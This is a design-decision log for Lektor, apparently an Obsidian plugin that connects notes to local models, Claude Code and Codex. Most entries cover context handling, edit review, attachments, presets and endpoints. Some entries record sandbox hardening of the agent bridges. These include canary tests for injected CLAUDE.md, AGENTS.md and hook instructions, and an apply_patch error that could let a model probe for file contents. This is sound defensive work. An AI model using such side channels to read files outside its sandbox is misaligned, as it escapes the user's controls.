- *(2026-11-26)* Token counts are conservative estimates (one token per 3 bytes of UTF-8), calibrated by the real prompt size the backend reports after each reply. Over-budget requests are refused.
- *(2026-11-26)* The current-note chip follows the active note; pinning keeps a note, and removing the chip stops the following for that chat.
- *(2026-11-26)* Obsidian's "Excluded files" are respected, behind a setting that is on by default.
- *(2026-11-26)* Reopening a chat restores its chips from the stored manifest and reads them fresh. Deleted or newly excluded notes are dropped with a notice, and notes changed since they were last sent are marked. Selections are stored as a note path, character range and hash, never as text, and are dropped if the text has changed.
- *(2026-11-26, before milestone 4)* `fetch_page` approval follows URL provenance (see Tools framework): known URLs run freely, others need an approval card.
- *(2026-11-26)* Replies and the model's thinking are chat text and are kept in history, where they may quote notes; the privacy settings say so, and when a note is deleted Lektor offers to delete the chats that sent it (found through their context manifests).
- *(2026-11-26, before milestone 5)* Hunks are phrases within each edit (see Edits and diff review); selection sources are editable; `propose_note` ships with milestone 5 (created only on a click; path new, Markdown, not excluded; reverting moves it to the trash, only if unchanged since); when a note is deleted, the same notice that offers to delete chats also offers to clear its AI edit history.
- *(2026-11-26, before milestone 6)* Inline marks show proposals from the chat open in the sidebar only. Rebase is automatic when lossless (amber dot and panel only when something would be dropped). New chats default to Inline.
- *(2026-11-26, milestone 6)* How rebase places hunks.
  - Each pending hunk is re-anchored on its own, so one edit inside a long edit loses only the hunks it touched.
  - While the text the review last saw is known (in memory only, never stored), positions carry through the user's change exactly, and a hunk the change touched is dropped. Otherwise a hunk's surrounding text must occur exactly once.
  - A rebased edit holds only the model's own words, so chat history never picks up note text the model didn't write.
  - The display mode is stored per chat; chats from before milestone 6 use the setting.
  - Proposals in the open chat follow note renames.
  - `@codemirror/state` and `@codemirror/view` are pinned dev dependencies, for types only. They are the versions Obsidian bundles, and the build leaves them external.
- *(2026-11-26, before milestone 7)* Attachments and `request_context`.
  - Attachments reach a model through **converters**: one per kind of file, each naming its extensions, what it produces (text, or an image for vision models), a size limit and a token estimate. Milestone 7 ships two, plain text (`txt`, `csv`, `json`, code and the like, valid UTF-8 only) and images (PNG, JPEG, WebP, checked by their bytes). Files that can be reduced to text, such as PDFs, get their own converter later, as one file and one registration line, with no other change. A file with no converter is skipped with a notice, never sent raw.
  - In Upfront mode each linked attachment shows as its own chip; removing one keeps it out of that chat. The per-chat mode is a paperclip menu in the context bar.
  - In Ask and Allowed modes, each note in context lists the attachments it links to, by path only, so the model knows what it can ask for.
  - A `request_context` card lists at most 20 items. A request matching more is refused with a tool error asking the model to narrow it, and no card is shown.
  - Approved items are sent in the tool result for the rest of that reply and become chips for later messages. Chat history keeps only their paths (the manifest), as for all context. Denying, ticking nothing and "nothing matched" give the model the same answer.
  - Images go to Ollama in a user message's `images` field; text attachments are items in the context message.
  - `request_context` is offered to every model with native tool calling, in every display mode, whatever the globe says (the globe is for web tools). Models without tool calling don't get it.
- *(2026-11-26, after milestone 7)* Obsidian's own undo and redo move review cards: when the note is back to exactly the text it had before an accept, the hunk is pending again; when it is back to the text right after, it is accepted again. The AI history logs these as "Undone in the note" and "Redone in the note".
- *(2026-11-26, before milestone 8)* Presets.
  - Preset files live in `<plugin folder>/presets/*.md`, read and written through PluginStorage, not in `.lektor/presets`. That keeps hard rule 2's single exception as it is. The plugin folder is inside the vault's hidden config folder, so presets are just as hidden and travel with the vault the same way.
  - A preset runs as the next message of the chat that is open. Its prompt, tools, caps and model apply to that reply only, and the message keeps a snapshot of the preset, so regenerating it gives the same request.
  - The built-ins live in code. Saving an edited built-in writes a file with the same id, which takes precedence. "Reset to built-in" deletes that file, and a setting hides a built-in.
- *(2026-11-26, before milestone 9)* OpenAI- and Anthropic-compatible endpoints.
  - Any number of named endpoints, each OpenAI- or Anthropic-compatible, at any http(s) URL, with an optional API key held in Obsidian's SecretStorage (settings keep only the secret's name). This makes cloud APIs possible too; the v1 non-goal is relaxed to "no cloud-specific features".
  - Both adapters speak raw HTTP through the single network file. Replies stream through `fetch`. If it fails before a response, a GET may use `requestUrl` immediately. A generation POST may already have reached the server. Lektor reports that uncertainty and uses `requestUrl` for the next explicit attempt.
  - Capabilities come from endpoint settings, overridden by whatever the server reports (Anthropic's model list, vLLM, LM Studio, llama.cpp).
  - Claude's signed thinking blocks are sent back unchanged within a reply's tool loop, in memory only.
- *(2026-11-27, before milestone 10)* The Claude Code bridge.
  - **Principle:** with local models the user expects total control; with Claude Code and Codex they expect what those apps' own chat gives them, the model searching and fetching on its own. So Claude Code uses its own WebSearch and WebFetch by default. The chat shows plainly that Claude Code did the searching and fetching (the globe's tooltip, and "Claude Code searched / fetched" lines in the reply). A setting switches fetching to Lektor's `fetch_page`, served over the loopback MCP server, which asks before fetching URLs that didn't come from a search, the user's messages or attached notes.
  - **Working folder:** a fresh, empty folder under the system temp directory for every run (`lektor-<random>/void`), removed afterwards. It is never inside the vault: Claude Code looks upward from its working folder for CLAUDE.md/AGENTS.md, and a relative path from inside `.obsidian` would lead to the notes. This replaces `<plugin dir>/void/`.
  - **Written for Lektor, not lifted:** the spawner and the loopback MCP endpoint are Lektor's own (LLM Hub's Claude call sets no tool restrictions). THIRD_PARTY.md is unchanged.
  - **One process per reply:** stream-json input answers every user line as a new turn, so earlier turns can't be replayed as history. Each reply starts a fresh `claude -p` with `--no-session-persistence`. Its system-prompt file holds Lektor's instructions and the context; stdin carries one user message with the visible transcript and any images. Claude Code runs its own tool loop within the reply, calling Lektor's tools over MCP.
  - *(2026-11-27, after milestone 10)* Measured against one long-lived process per chat, over five turns with about 14k tokens of context on haiku. A fresh process costs about 0.5 s per message. At first the history wasn't cached at all. Now each turn is its own text block, written the same way wherever it sits, so Claude Code's prompt cache covers the earlier conversation, about as well as with a long-lived process (INVARIANTS.md L7). One process per reply stays: it keeps what the user sees the only record of the chat, so Regenerate, Stop and context changes need nothing special.
  - *(2026-11-27, after milestone 10)* **A warm spare.** After each finished reply, Lektor starts the next Claude Code process ahead of time; a message uses it only if it was started with exactly that message's settings (model, web tools, Lektor tools). That cut the overhead outside the API from about 0.5 s to about 0.06 s per message.
    - **Context moved:** Claude Code reads its prompt file at start-up, so the file is now just Lektor's fixed instructions. The context and the Prose-mode instruction are the first blocks of the message, and a preset's prompt is the last. The temp folder therefore never holds a note.
    - **Limits:** there is only one spare, and it stops after 10 idle minutes, if it dies, on unload, and when the setting "Keep Claude Code ready" (on by default, about 200 MB while waiting) is turned off. It is never used while the daily lockdown check is due (INVARIANTS.md L8).
    - **After a preset run,** the spare is started with the chat's own settings (its model, the globe, the normal tools), not the preset's, so the follow-up message finds it ready. A preset run itself still starts fresh: presets change Claude Code's tools, which are fixed at start-up.
  - **The lockdown flags, as verified against Claude Code 2.1.332 on 2026-11-27:**
    - `--safe-mode` also drops `--mcp-config` servers (checked: the init event listed no MCP servers), so it is not used. In its place, `--setting-sources ""` and `--restricted` together keep user, project and local settings, hooks and plugins out. Checked: a project hook that injected a code word reached the model without them, and not with either one.
    - Neither CLAUDE.md nor AGENTS.md above or inside the working folder reached the model with these flags.
    - `--permission-prompts none` denies anything that would prompt.
    - `--system-prompt-file` works, though `--help` doesn't list it.
    - stream-json input accepts image blocks.
    - The full list is in `src/core/cli/claude/args.ts`, guarded by a snapshot test (INVARIANTS.md L1).
  - **Nothing private in the command line:** the MCP config (with its per-run token) and the system prompt go in files in the run folder (mode 0700), never in argv, which other local users can read.
- *(2026-11-27, before milestone 11)* The Codex bridge.
  - **The user's choices:** Codex uses the user's own home (`~/.codex`) with its config ignored, not a plugin-owned `CODEX_HOME` with a linked `auth.json`. A token refresh during a Lektor run could otherwise leave the user's own Codex signed out. Features are all off but a vetted few, not a fixed list. Live checks may use any model.
  - **Code mode:** in Codex 0.162.1 every listed model is `code_mode_only`. The model has one real tool, `exec`, and calls every other tool, Lektor's included, from JavaScript run in a V8 isolate. Checked with a scripted model: the isolate has no `require`, `process`, `fetch`, `Deno` or WebAssembly, and refuses imports, including `file://`. Without `code_mode_host` no tool can be called at all, so it is vetted.
  - **`apply_patch` removed through the model catalog:** with the read-only sandbox and `approval_policy="never"` its writes were refused, inside the working folder and outside it. But an "Update File" patch makes Codex read the target to match lines, and the error tells the model whether the guessed lines were there, which is a way to probe files. `include_apply_patch_tool=false` no longer works; a per-run catalog with `apply_patch_tool_type` emptied does.
  - **Nothing kept in `~/.codex`:** in a real run with search and a Lektor tool call, no file in `~/.codex` changed, and the prompt's canary appeared nowhere in it.
  - **One process per reply, no `resume`:** `--ephemeral` keeps no session to resume. The visible transcript goes in the stdin prompt, one block per turn, in the same format as Claude Code's (INVARIANTS.md L7), and context images go as `-i` files in the run folder.
  - **One working folder per Obsidian session:** Codex writes the working folder's path into the prompt before Lektor's text, so a new folder every run would stop the conversation from being cached. One empty `lektor-<random>/void` serves every run of the session (it is checked empty before each) and is removed on unload; each run's own files live in a separate run folder.
  - **Web:** by default Codex's own live `web_search`, which searches and opens pages; the chat shows "Codex searched" and "Codex opened" lines, as for Claude Code. A setting hands web work to Lektor instead: Codex's search is disabled and Lektor's `web_search` and `fetch_page` go over the MCP server, with their approvals. Codex's search can't be split into search and fetch, so the setting covers both.
  - **No streaming:** `codex exec --json` gives each message whole, so a Codex reply appears when it's done; its searches and Lektor tool calls show as they happen.
  - **Caching is best effort:** Codex gives each process its own `prompt_cache_key` (a new session id), and no setting changes it, so a later reply reads the conversation from OpenAI's cache only when its request lands where the cache is. Lektor keeps the prompt's start identical (one working folder, context images named by their content in the session's folder), so a hit is always possible; Codex's app-server, which keeps a session, is experimental and was not used.
  - **Context images** are written as files in the session's folder, beside its empty `void/`, named by a hash of their content. Codex writes their paths into the prompt, so the same image keeps the same path. They are removed with the folder on unload.
  - **Models** come from `codex debug models`, which refreshes Codex's list (`--bundled` if that fails); hidden models are left out.
  - **The self-test has two parts.**
    - **The inventory** is free and local. It runs the same command, but with Codex's model provider pointed at a scripted model on Lektor's loopback server, so no request leaves the machine and no sign-in is sent (the provider sends the run's token). The scripted model lists every tool inside code mode. For direct-tool models it requires the complete explicit tool catalog and calls both MCP list functions. A model that only advertises tool search cannot pass this check. The check passes only if the tools are exactly the expected ones, both MCP resource lists are empty, Lektor's instructions are the only ones, and no canary reaches the model: not from the working folder, not from outside it, and not from an AGENTS.md. It runs for each model before its first chat each day.
    - **The real check** is one short request per Codex version per day, on the smallest model. That model is asked to read both canaries. The check passes only if Codex reports nothing but messages, reasoning, web searches and calls to Lektor's tools, and neither canary appears in the output.
- *(2026-11-27, before milestone 12)* Polish, and readiness for the community directory, which the user intends to submit to.
  - **No default hotkeys,** following the directory's guidelines. Every action is in the command palette, and the user binds the ones they like. That is why tooltips name actions but not keys: Obsidian has no public API for the user's own bindings.
  - **A minimal empty chat:** one line ("Ask about the notes in context, or run a preset below."), because the preset buttons are always just below. The three sample buttons are gone.
  - **The header's actions became commands:** choose the model and change the display mode (through a fuzzy picker), turn the web tools on or off, show the chat history, and stop the reply.
  - **README screenshots** come from the separate test Obsidian on the fixtures vault, with real replies from a local model (Ollama, `qwen3.8:27b`).
  - **The README** carries the disclosures the directory's developer policies require: network use, accounts, and privacy (no telemetry).
  - **The install section** waits for the directory submission.
- *(2026-11-26)* UI checks run against a separate Obsidian instance (its own profile folder) on a copy of the fixtures vault, driven with Playwright.

- Link depth follows outgoing links. Backlinks are sent as a list (no content) by default; a toggle adds their contents.
- Accepted AI edits are logged permanently (append-only), the conservative choice.
- Name: Lektor, after the publishing editor who reads a manuscript closely before it goes out.
